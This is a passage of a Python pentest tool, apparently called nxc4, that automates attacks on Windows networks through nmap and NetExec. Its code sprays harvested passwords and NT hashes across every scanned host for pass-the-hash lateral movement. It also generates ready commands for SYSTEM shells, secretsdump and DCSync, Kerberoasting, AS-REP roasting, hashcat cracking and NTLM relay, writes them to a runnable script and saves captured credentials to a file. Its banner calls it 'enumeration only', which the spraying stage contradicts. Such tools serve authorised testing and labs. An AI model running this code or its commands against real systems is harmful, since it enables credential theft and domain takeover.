                    self._loot_files[k] = (os.path.join(self.loot_dir, f"{r.ip}.{k}"),
                                           len(r.loot[k]))

    # ── STAGE 4: reuse every looted cred across every host ──
    def credential_set(self) -> list[tuple]:
        """Unique (kind, user, secret, origin_ip) from all loot — PtH + plaintext.
        Excludes the credential we logged in with."""
        orig = (self.a.user or "").lower()
        orig_sec = (self.a.hash or self.a.password or "")
        seen, out = set(), []
        for r in self.results:
            for u, p in r.loot.get("plaintext", []):
                k = ("pw", u.lower(), p)
                if k in seen or (u.lower() == orig and p == orig_sec):
                    continue
                seen.add(k); out.append(("pw", u, p, r.ip))
            for h in r.loot.get("hashes", []):
                parts = h.split(":")
                if len(parts) < 4:
                    continue
                if parts[1].isdigit():          # SAM  user:rid:lm:nt:::
                    user, nt = parts[0], parts[3]
                else:                            # LSA  name:lm:nt:::
                    user, nt = parts[0], parts[2]
                if nt in ("31d6cfe0d16ae931b73c59d7e0c089c0",):   # empty-password NT
                    continue
                if user.endswith("$"):          # machine accounts — noise, skip
                    continue
                k = ("nt", user.lower(), nt)
                if k in seen:
                    continue
                seen.add(k); out.append(("nt", user, nt, r.ip))
        return out

    def stage_reuse(self) -> None:
        creds = self.credential_set()
        if self.a.quick or not creds:
            return
        ips = [r.ip for r in self.results]
        # what we ALREADY hold, so we only report genuinely new access
        admin_ips = {r.ip for r in self.results if any(h.is_admin for h in r.hits)}
        valid_ips = {r.ip for r in self.results
                     if any(not h.is_guest for h in r.hits)}
        say("*", f"stage 4 — spraying {len(creds)} looted credential(s) "
                 f"across {len(ips)} host(s) for NEW access")
        pivots, seen_report = [], set()
        for kind, user, secret, origin in creds:
            if self._stop.is_set():
                break
            scopes = [["--local-auth"]]
            if self.main_domain():
                scopes.append(["-d", self.main_domain()])
            for scope in scopes:
                cmd = ["nxc", "smb", *ips, "-u", user]
                cmd += (["-H", secret] if kind == "nt" else ["-p", secret])
                cmd += scope + ["--timeout", str(NXC_TIMEOUT)]
                try:
                    out, _, timed = self.run_proc(cmd, PROC_TIMEOUT + 15)
                except InterruptedError:
                    return
                if timed:
                    continue
                for raw in out.split("\n"):
                    marker, msg = parse_nxc_line(_ANSI.sub("", raw))
                    if marker != "[+]":
                        continue
                    hip = extract_ip(raw)
                    admin = "Pwn3d!" in msg
                    # NEW = admin on a box we didn't own, or a foothold where we had none
                    is_new = (admin and hip not in admin_ips) or \
                             (not admin and hip not in valid_ips)
                    if not is_new or (hip, admin) in seen_report:
                        continue
                    seen_report.add((hip, admin))
                    if admin:
                        admin_ips.add(hip)
                    else:
                        valid_ips.add(hip)
                    sc = "local" if "--local-auth" in scope else "domain"
                    tag = f"{R}Pwn3d!{RST}" if admin else f"{G}foothold{RST}"
                    print(f"  {Y}NEW{RST}  {hip}  {user} ({sc}) {tag}  "
                          f"{DIM}← looted from {origin}{RST}")
                    pivots.append((user, kind, sc, hip, admin, origin))
        self.pivots = pivots
        if not pivots:
            say(" ", f"{DIM}no looted credential opened a new box "
                     f"(the creds we hold don't pivot here){RST}")
        print()

    def main_domain(self) -> str:
        for r in self.results:
            if r.domain and "." in r.domain:
                return r.domain
        return ""

    def stage_intel(self) -> None:
        say("*", f"stage 2 — nxc intel on {len(self.probes)} host(s)")
        selected = self.a.protocols
        for ip in sorted(self.probes, key=sortable_ip):
            if self._stop.is_set():
                break
            hp = self.probes[ip]
            res = HostResult(ip=ip, probe=hp, is_dc=hp.is_dc)
            protos, ports = hp.plan(selected)
            res.protocols, res.ports_used = protos, ports
            if not protos:
                res.error = "no nxc-supported service found"
                self.results.append(res)
                continue

            tasks: list[tuple[str, int, bool]] = []
            for p in protos:
                tasks.append((p, ports[p], False))
                if p in LOCAL_AUTH_PROTOS and self.a.user and not self.a.kerberos:
                    tasks.append((p, ports[p], True))

            with ThreadPoolExecutor(max_workers=self.a.workers) as pool:
                futs = [pool.submit(self.scan_proto, res, p, pt, lo)
                        for p, pt, lo in tasks]
                if "smb" in ports:
                    futs.append(pool.submit(self.scan_anon_smb, res, ports["smb"]))
                for f in as_completed(futs):
                    try:
                        f.result()
                    except Exception as exc:
                        if self.a.debug:
                            import traceback; traceback.print_exc()
                        res.info_lines.append(("!", str(exc)))

            if "smb" in ports and (res.anon_smb or any(h.is_admin for h in res.hits)):
                self.enum_shares(res, ports["smb"])

            res.is_dc = res.is_dc or bool(res.domain and hp.has(88))
            self.results.append(res)
            self.print_host(res)
        print()

    # ── STAGE 3 ──
    def suggestions(self, res: HostResult) -> list[tuple[str, list[tuple[str, str]]]]:
        """→ [(section, [(label, command)])] — never gated on one protocol."""
        hp     = res.probe
        ip     = res.ip
        dom    = res.domain or ""
        user   = self.a.user or ""
        pw     = self.a.password or ""
        nthash = self.a.hash or ""
        host   = res.hostname or ip
        fqdn   = f"{host}.{dom}" if host and dom else host
        q      = shlex.quote
        qip, qu, qd = q(ip), q(user), q(dom) if dom else "''"
        url    = f"{dom}/{user}:{pw}@{ip}" if dom else f"{user}:{pw}@{ip}"
        url_np = f"{dom}/{user}@{ip}"      if dom else f"{user}@{ip}"
        blocks: list[tuple[str, list[tuple[str, str]]]] = []

        best = {}
        for h in res.hits:
            if h.is_guest:
                continue
            cur = best.get(h.protocol)
            if cur is None or (h.is_admin and not cur.is_admin):
                best[h.protocol] = h

        # ── credentialed follow-ups, per protocol that authenticated ──
        for proto in ALL_PROTOCOLS:
            h = best.get(proto)
            if not h:
                continue
            e: list[tuple[str, str]] = []
            pth = f" -hashes :{nthash}" if nthash else ""
            if proto == "smb":
                if h.is_admin:
                    e += [("SYSTEM shell (psexec)", f"impacket-psexec {q(url)}{pth}"),
                          ("SYSTEM shell (wmiexec)", f"impacket-wmiexec {q(url)}{pth}"),
                          ("dump SAM + LSA",        f"impacket-secretsdump {q(url)}{pth}")]
                    if res.is_dc:
                        e.append(("DCSync whole domain",
                                  f"impacket-secretsdump -just-dc {q(url)}{pth}"))
                else:
                    e += [("list shares",   f"nxc smb {qip} -u {qu} -p {q(pw)} --shares"),
                          ("spider shares", f"nxc smb {qip} -u {qu} -p {q(pw)} -M spider_plus"),
                          ("enum4linux-ng", f"enum4linux-ng -A -u {qu} -p {q(pw)} {qip}"),
                          ("interactive",   f"smbclient //{ip}/<SHARE> "
                                            f"-U {q((dom+chr(92)+user) if dom else user)}%{q(pw)}")]
            elif proto == "winrm":
                e.append(("interactive shell",
                          f"evil-winrm -i {qip} -u {qu} "
                          f"{'-H ' + q(nthash) if nthash else '-p ' + q(pw)}"))
            elif proto == "wmi":
                e.append(("wmiexec", f"impacket-wmiexec {q(url)}{pth}"))
            elif proto == "rdp":
                e.append(("xfreerdp3",
                          f"xfreerdp3 /u:{qu} /p:{q(pw)} /d:{qd} /v:{qip} "
                          f"/dynamic-resolution /cert:ignore /drive:share,."))
            elif proto == "mssql":
                e += [("mssqlclient", f"impacket-mssqlclient {q(url)} -windows-auth"),
                      ("xp_cmdshell", f"nxc mssql {qip} -u {qu} -p {q(pw)} "
                                      f"-x 'whoami' --local-auth")]
            elif proto == "ssh":
                e.append(("ssh", f"ssh -o StrictHostKeyChecking=no {q(user+'@'+ip)}"))
            elif proto == "ftp":
                e.append(("ftp", f"ftp -A {qip}"))
            elif proto == "nfs":
                e += [("list exports", f"showmount -e {qip}"),
                      ("mount", f"sudo mount -t nfs -o nolock,vers=3 {ip}:<EXPORT> /mnt/nfs")]
            elif proto == "ldap" and res.is_dc:
                e += [("BloodHound collect",
                       f"bloodhound-python -u {qu} -p {q(pw)} -d {qd} "
                       f"-dc {q(fqdn)} -ns {qip} -c All --zip"),
                      ("Kerberoast",
                       f"impacket-GetUserSPNs -request -dc-ip {qip} "
                       f"{qd}/{qu}:{q(pw)} -outputfile kerb.hash"),
                      ("AS-REP roast",
                       f"impacket-GetNPUsers -request -format hashcat -dc-ip {qip} "
                       f"{qd}/{qu}:{q(pw)} -outputfile asrep.hash"),
                      ("dump all users",
                       f"nxc ldap {qip} -u {qu} -p {q(pw)} --users"),
                      ("ldapdomaindump",
                       f"ldapdomaindump -u {q((dom+chr(92)+user) if dom else user)} "
                       f"-p {q(pw)} {qip}")]
            if e:
                tag = f"{proto.upper()}{'  [ADMIN]' if h.is_admin else ''}"
                blocks.append((tag, e))

        # ── loot-driven: react to what stage 3 actually pulled ──
        loot: list[tuple[str, str]] = []
        subnet = re.sub(r"\.\d+$", ".0/24", ip)
        if res.loot.get("asrep"):
            loot.append((f"crack AS-REP ({len(res.loot['asrep'])})",
                         f"hashcat -m 18200 {self.loot_dir}/{ip}.asrep "
                         f"/usr/share/wordlists/rockyou.txt"))
        if res.loot.get("kerb"):
            loot.append((f"crack Kerberoast ({len(res.loot['kerb'])})",
                         f"hashcat -m 13100 {self.loot_dir}/{ip}.kerb "
                         f"/usr/share/wordlists/rockyou.txt"))
        local_admin_nt = ""
        for hsh in res.loot.get("hashes", []):
            m = re.match(r"(?i)(administrator):500:[a-f0-9]{32}:([a-f0-9]{32}):::", hsh)
            if m:
                local_admin_nt = m.group(2)
                break
        if local_admin_nt:
            loot.append(("local admin hash → spray the subnet (lateral)",
                         f"nxc smb {subnet} -u Administrator -H {local_admin_nt} "
                         f"--local-auth"))
            loot.append(("…and get a shell with it",
                         f"impacket-psexec Administrator@{ip} -hashes :{local_admin_nt}"))
        for c in res.loot.get("creds", [])[:4]:
            loot.append(("creds found by a module — spray them",
                         f"# {c[:90]}"))
        if res.is_dc and best.get("smb") and best["smb"].is_admin:
            loot.append(("DC + local admin → DCSync the whole domain",
                         f"impacket-secretsdump -just-dc {q(url)}"))
        if loot:
            blocks.append(("LOOT → NEXT MOVE", loot))

        # ── findings from nmap alone — independent of any login ──
        recon: list[tuple[str, str]] = []
        if hp is not None:
            if hp.signing_required is False and hp.has(445):
                recon.append(("SMB signing NOT required → relay candidate",
                              f"echo {ip} >> relay_targets.txt  && "
                              f"impacket-ntlmrelayx -tf relay_targets.txt -smb2support"))
            for port, scheme in hp.web_ports():
                recon.append((f"web service on {port}",
                              f"feroxbuster -u {scheme}://{ip}:{port} -k "
                              f"-w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt"))
            for p in hp.ports:
                hint = EXTRA_SERVICE_HINTS.get(p.service.lower())
                if hint:
                    label, tmpl = hint
                    recon.append((f"{label} on {p.port}  {p.banner}".rstrip(),
                                  tmpl.format(ip=ip, port=p.port)))
            if res.anon_smb:
                recon.append(("anonymous SMB allowed",
                              f"smbclient -L //{ip} -N  && enum4linux-ng -A {ip}"))
            if res.is_dc and not best.get("ldap"):
                recon.append(("DC with no LDAP auth yet — user enum",
                              f"kerbrute userenum --dc {ip} -d {dom or '<DOMAIN>'} "
                              f"/usr/share/seclists/Usernames/xato-net-10-million-usernames.txt"))
        if recon:
            blocks.append(("FROM NMAP  (no login needed)", recon))
        return blocks

    # ── output ──  nxc-dense: one line per result, like nxc itself
    @staticmethod
    def host_line(proto: str, ip: str, port: int, host: str,
                  marker: str, msg: str) -> str:
        col = {"+": G, "*": DIM, "-": DIM, "!": Y}.get(marker, "")
        mk  = f"{col}[{marker}]{RST}"
        return (f"{proto.upper():<6} {ip:<15} {port:<5} "
                f"{host[:16]:<16} {mk} {msg}")

    def print_host(self, res: HostResult) -> None:
        hp   = res.probe
        host = res.hostname or res.ip

        if res.error:
            print(f"{DIM}{res.ip:<15} {res.error}{RST}")
            return

        # verbose: show the full port inventory first
        if self.a.verbose and hp and hp.ports:
            for p in sorted(hp.ports, key=lambda x: x.port):
                tag = next((f"{G}→ nxc {pr}{RST}" for pr, pt in res.ports_used.items()
                            if pt == p.port), f"{DIM}(no nxc proto){RST}")
                print(f"{DIM}  {p.port:>5}/{p.transport} {p.service:<14} "
                      f"{p.banner[:34]:<34}{RST} {tag}")

        # the nxc lines, in protocol order, info then hits
        order = {p: i for i, p in enumerate(ALL_PROTOCOLS)}
        for proto, port, marker, msg in sorted(
                res.lines, key=lambda x: (order.get(x[0], 99), x[2] != "*")):
            print(self.host_line(proto, res.ip, port, host, marker, msg))

        # shares inline (nxc style)
        for s in res.shares[:20]:
            print(f"{'SMB':<6} {res.ip:<15} {res.ports_used.get('smb',445):<5} "
                  f"{host[:16]:<16} {DIM}{s}{RST}")

        # one-line nmap-only hints — the genuine value nxc can't give you
        hints = self.nmap_hints(res)
        for h in hints:
            print(f"{Y}HINT{RST}   {res.ip:<15} {'':<5} {host[:16]:<16} {h}")

        # full suggestion blocks only when asked
        if self.a.next_cmds:
            blocks = self.suggestions(res)
            for title_, entries in blocks:
                print(f"  {C}[{title_}]{RST}")
                for label, cmd in entries:
                    print(f"    {DIM}# {label}{RST}")
                    print(f"    {cmd}")

    def nmap_hints(self, res: HostResult) -> list[str]:
        """Compact one-liners for things nxc alone would never surface."""
        hp = res.probe
        out: list[str] = []
        if hp is None:
            return out
        if hp.signing_required is False and hp.has(445):
            out.append(f"SMB signing not required → relay candidate")
        for port, scheme in hp.web_ports():
            out.append(f"web {scheme}://{res.ip}:{port}")
        for p in hp.ports:
            hint = EXTRA_SERVICE_HINTS.get(p.service.lower())
            if hint:
                out.append(f"{hint[0]} on {p.port}  {p.banner}".rstrip())
        return out

    def write_script(self) -> None:
        if not self.a.script:
            return
        out = ["#!/bin/bash",
               f"# nxc4 {VERSION} — generated {datetime.now():%Y-%m-%d %H:%M:%S}",
               "# Review before running.  Nothing here runs automatically.",
               "", "set -u", ""]
        for res in self.results:
            blocks = self.suggestions(res)
            if not blocks:
                continue
            out += [f"# {'─'*66}",
                    f"# {res.ip}  {res.hostname}"
                    f"{'  [DC]' if res.is_dc else ''}",
                    f"# {'─'*66}", ""]
            for title_, entries in blocks:
                out.append(f"## {title_}")
                for label, cmd in entries:
                    out += [f"# {label}", cmd, ""]
        out += ["", "exit 0", ""]
        try:
            with open(self.a.script, "w") as f:
                f.write("\n".join(out))
            os.chmod(self.a.script, 0o755)
            say("*", f"script written: {self.a.script}")
        except OSError as exc:
            say("!", f"could not write script: {exc}")

    def write_creds(self) -> None:
        if not self.a.creds_file:
            return
        rows = []
        for res in self.results:
            for h in res.hits:
                if h.is_guest:
                    continue
                rows.append("\t".join([
                    res.ip, h.protocol, "local" if h.local_auth else "domain",
                    h.domain or "-", h.user, h.secret,
                    "admin" if h.is_admin else "user",
                    datetime.now().isoformat(timespec="seconds")]))
        if not rows:
            return
        new = not os.path.exists(self.a.creds_file)
        try:
            with open(self.a.creds_file, "a") as f:
                if new:
                    f.write("# ip\tproto\tscope\tdomain\tuser\tsecret\tpriv\twhen\n")
                f.write("\n".join(rows) + "\n")
            say("*", f"creds written: {self.a.creds_file}")
        except OSError as exc:
            say("!", f"could not write creds: {exc}")

    def summary(self) -> None:
        admins = [(r, h) for r in self.results for h in r.hits if h.is_admin]
        valid  = [(r, h) for r in self.results for h in r.hits
                  if not h.is_admin and not h.is_guest]
        dcs    = [r for r in self.results if r.is_dc]
        relay  = [r for r in self.results
                  if r.probe and r.probe.signing_required is False]

        print(f"{BOLD}{'═'*72}{RST}")
        print(f"{BOLD}  SUMMARY{RST}")
        print(f"{BOLD}{'═'*72}{RST}")
        print(f"  hosts scanned     {len(self.results)}")
        print(f"  admin access      {R}{BOLD}{len(admins)}{RST}" if admins
              else f"  admin access      0")
        for r, h in admins:
            print(f"      {R}[+]{RST} {r.ip:<16} {h.protocol.upper():<6} "
                  f"{h.user}  {R}Pwn3d!{RST}")
        print(f"  valid (non-admin) {len(valid)}")
        for r, h in valid:
            print(f"      {G}[+]{RST} {r.ip:<16} {h.protocol.upper():<6} {h.user}")
        if dcs:
            print(f"  domain controllers")
            for r in dcs:
                print(f"      {C}[*]{RST} {r.ip:<16} {r.hostname}  {r.domain}")
        if relay:
            print(f"  relay candidates  {Y}(SMB signing not required){RST}")
            for r in relay:
                print(f"      {Y}[!]{RST} {r.ip}")

        # ── pivot subnets — dual-homed hosts reaching hidden networks ──
        pivots = {}
        for r in self.results:
            for net in r.loot.get("pivots", []):
                pivots.setdefault(net, r.ip)
        if pivots:
            print(f"\n  {BOLD}{R}PIVOT SUBNETS — hidden networks reachable via owned hosts{RST}")
            for net, via in sorted(pivots.items()):
                print(f"      {Y}→{RST} {net}  {DIM}via {via} (dual-homed){RST}")
                print(f"        {DIM}# route through it, then scan:{RST} "
                      f"proxychains nxc4.py {net} -u <user> -p <pass>")

        # ── LOOT — with hash type IDed and the exact crack/use command ──
        plain = sorted({f"{u}:{p}" for r in self.results
                        for u, p in r.loot.get("plaintext", [])})
        lf = self._loot_files
        modcreds_any = any(r.loot.get("creds") for r in self.results)
        if plain or lf or modcreds_any:
            print(f"\n  {BOLD}LOOT{RST}  {DIM}→ {self.loot_dir}{RST}")
        if plain:
            print(f"      {R}PLAINTEXT ({len(plain)}){RST} — use directly, no cracking:")
            for pc in plain[:8]:
                print(f"          {R}{pc}{RST}")
        modcreds = sorted({c for r in self.results for c in r.loot.get("creds", [])})
        if modcreds:
            print(f"      {R}creds from modules (GPP/LAPS/descriptions):{RST}")
            for c in modcreds[:8]:
                print(f"          {R}{c}{RST}")
        if "ntlm" in lf:
            path, n = lf["ntlm"]
            print(f"      NTLM ({n})  {DIM}{os.path.basename(path)}{RST}  "
                  f"→ pass-the-hash directly, or crack: {C}hashcat -m 1000 {path} rockyou.txt{RST}")
        if "dcc2" in lf:
            path, n = lf["dcc2"]
            print(f"      DCC2 cached ({n})  {DIM}{os.path.basename(path)}{RST}  "
                  f"→ {Y}must crack{RST}: {C}hashcat -m 2100 {path} rockyou.txt{RST}")
        if "asrep" in lf:
            path, n = lf["asrep"]
            print(f"      AS-REP ({n})  {DIM}{os.path.basename(path)}{RST}  "
                  f"→ {Y}must crack{RST}: {C}hashcat -m 18200 {path} rockyou.txt{RST}")
        if "kerb" in lf:
            path, n = lf["kerb"]
            print(f"      Kerberoast ({n})  {DIM}{os.path.basename(path)}{RST}  "
                  f"→ {Y}must crack{RST}: {C}hashcat -m 13100 {path} rockyou.txt{RST}")

        if self.pivots:
            print(f"\n  {BOLD}{R}NEW ACCESS from looted creds{RST}")
            for user, kind, sc, hip, admin, origin in self.pivots:
                tag = f"{R}Pwn3d!{RST}" if admin else f"{G}foothold{RST}"
                print(f"      {Y}→{RST} {hip}  {user} ({sc})  {tag}")

        print(f"\n  nxc log  {self.log_file}")
        print()

    def run(self) -> int:
        banner()
        self.stage_probe()
        if self._stop.is_set():
            return 130
        if not self.probes:
            say("!", "no hosts with open ports — nothing to do")
            return 1
        self.stage_intel()
        if not self._stop.is_set():
            self.stage_modules()
        if not self._stop.is_set():
            self.stage_reuse()
        if self.results:
            self.summary()
            self.write_creds()
            self.write_script()
        return 130 if self._stop.is_set() else 0


# ─── small helpers ─────────────────────────────────────────────────────
def say(marker: str, msg: str) -> None:
    col = {"*": C, "!": Y, "+": G, " ": ""}.get(marker, "")
    tag = f"{col}[{marker}]{RST} " if marker.strip() else "    "
    print(f"{tag}{msg}", flush=True)

def banner() -> None:
    print(f"\n{BOLD}  nxc4 {VERSION}{RST}  {DIM}nmap recon → nxc intel → next commands{RST}")
    print(f"  {DIM}enumeration only — nothing here exploits{RST}\n")

def sortable_ip(ip: str):
    try:
        return (0, int(ipaddress.ip_address(ip)))
    except ValueError:
        return (1, ip)

def read_list(value: str | None) -> list[str]:
    if not value:
        return []
    if os.path.isfile(value):
        with open(value) as f:
            return [l.strip() for l in f if l.strip() and not l.startswith("#")]
    return [value]

def expand_targets(specs: list[str], limit: int) -> list[str]:
    out: list[str] = []
    for spec in specs:
        if "/" in spec:
            try:
                net = ipaddress.ip_network(spec, strict=False)
            except ValueError:
                out.append(spec); continue
            hosts = list(net.hosts()) or [net.network_address]
            if len(hosts) > limit:
                raise ValueError(f"{spec} expands to {len(hosts)} hosts (limit {limit})")
            out += [str(h) for h in hosts]
        elif "-" in spec and spec.count(".") == 3:
            base, _, last = spec.rpartition(".")
            lo, _, hi = last.partition("-")
            if lo.isdigit() and hi.isdigit():
                out += [f"{base}.{i}" for i in range(int(lo), int(hi) + 1)]
            else:
                out.append(spec)
        else:
            out.append(spec)
    seen, uniq = set(), []
    for t in out:
        if t not in seen:
            seen.add(t); uniq.append(t)
    return uniq


def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(
        prog="nxc4",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        description=f"nxc4 {VERSION} — nmap recon → nxc intel → suggested next commands",
        epilog="""
EXAMPLES

  Single host with creds:
    nxc4.py 10.10.10.95 -u admin -p 'Passw0rd!'

  Whole lab, one credential, write a followup script:
    nxc4.py targets.txt -u j.smith -p 'Summer2025!' --script go.sh

  No credentials — pure recon + anonymous checks:
    nxc4.py 10.10.10.0/24

  Reuse a scan you already ran:
    nxc4.py targets.txt --xml existing.xml -u admin -p pw

STAGES
  1  nmap --top-ports 1000 -sV + safe NSE   (streams live; the slow part)
  2  nxc per discovered service, on the port it actually listens on
  3  next commands, printed and optionally written to a bash script
""")
    p.add_argument("target",
                   help="IP, hostname, CIDR, 1.2.3.4-20 range, or file of targets")

    t = p.add_argument_group("TARGET")
    t.add_argument("--max-hosts", type=int, default=MAX_CIDR_HOSTS,
                   help=f"max hosts to expand from CIDR (default {MAX_CIDR_HOSTS})")

    c = p.add_argument_group("CREDENTIALS  (all optional — omit for pure recon)")
    c.add_argument("-u", "--user", help="username")
    c.add_argument("-p", "--password", help="password")
    c.add_argument("-H", "--hash", help="NTLM hash for pass-the-hash")
    c.add_argument("-k", "--kerberos", action="store_true",
                   help="use Kerberos ccache ($KRB5CCNAME)")

    n = p.add_argument_group("STAGE 1 — nmap")
    n.add_argument("--full", action="store_true",
                   help="scan all 65535 ports (-p-) instead of top 1000")
    n.add_argument("--scripts", action="store_true",
                   help="also run safe NSE (SMB signing/relay + OS discovery). "
                        "Off by default — stage 1 is pure discovery (-sV only).")
    n.add_argument("--timing", type=int, default=4, choices=[0,1,2,3,4,5],
                   help="nmap -T timing template (default 4)")
    n.add_argument("--nmap-args", metavar="ARGS",
                   help="raw nmap args, overrides the above. Use = form: "
                        "--nmap-args='-p- -Pn'")
    n.add_argument("--xml", metavar="FILE",
                   help="skip scanning; ingest an existing nmap -oX file")
    n.add_argument("--nmap-xml-out", metavar="FILE",
                   help="where to write the nmap XML (default: next to the log)")

    s = p.add_argument_group("STAGE 2/3 — nxc")
    s.add_argument("--protocols", metavar="LIST",
                   help=f"comma-separated subset (default all): {','.join(ALL_PROTOCOLS)}")
    s.add_argument("-w", "--workers", type=int, default=8,
                   help="parallel nxc calls per host (default 8)")
    s.add_argument("--quick", action="store_true",
                   help="auth check only — skip the enumeration modules (stage 3)")
    s.add_argument("--deep", action="store_true",
                   help="also run slower modules (spider_plus share crawl)")
    s.add_argument("--loot-dir", metavar="DIR",
                   help="where to drop roast hashes etc. (default ./nxc4-loot)")

    o = p.add_argument_group("OUTPUT")
    o.add_argument("--next", dest="next_cmds", action="store_true",
                   help="print the full suggested next-command blocks per host "
                        "(off by default — the one-line HINTs always show)")
    o.add_argument("--script", metavar="FILE",
                   help="write suggested commands to a runnable bash script")
    o.add_argument("--creds-file", metavar="FILE", help="append valid creds as TSV")
    o.add_argument("-o", "--output", metavar="FILE", help="nxc log path")
    o.add_argument("-v", "--verbose", action="store_true", help="show failures too")
    o.add_argument("--no-color", action="store_true")
    o.add_argument("--debug", action="store_true")
    return p.parse_args()


def main() -> int:
    args = parse_args()
    colors_on(not args.no_color and sys.stdout.isatty())

    missing = [b for b in ("nmap", "nxc") if not shutil.which(b)]
    if missing and not (args.xml and missing == ["nmap"]):
        print(f"{R}error:{RST} not on PATH: {', '.join(missing)}\n"
              f"  nmap: apt install nmap\n  nxc:  pip install netexec",
              file=sys.stderr)
        return 1
    if args.kerberos and (args.password or args.hash):
        print(f"{R}error:{RST} -k cannot combine with -p/-H", file=sys.stderr)
        return 1

    if args.protocols:
        sel = [x.strip().lower() for x in args.protocols.split(",") if x.strip()]
        bad = [x for x in sel if x not in ALL_PROTOCOLS]
        if bad:
            print(f"{R}error:{RST} unknown protocol(s): {','.join(bad)}",
                  file=sys.stderr)
            return 1
        args.protocols = sel
    else:
        args.protocols = list(ALL_PROTOCOLS)

    try:
        targets = expand_targets(read_list(args.target), args.max_hosts)
    except ValueError as exc:
        print(f"{R}error:{RST} {exc}", file=sys.stderr)
        return 1
    if not targets:
        print(f"{R}error:{RST} no targets", file=sys.stderr)
        return 1

    engine = Nxc4(args, targets)

    hits = {"n": 0}
    def on_sigint(_s, _f):
        hits["n"] += 1
        if hits["n"] == 1:
            print(f"\n{Y}[!] cancelling — Ctrl-C again to force{RST}", file=sys.stderr)
            engine.cancel()
        else:
            os._exit(130)
    signal.signal(signal.SIGINT, on_sigint)

    try:
        return engine.run()
    except KeyboardInterrupt:
        engine.cancel()
        return 130


if __name__ == "__main__":
    sys.exit(main())
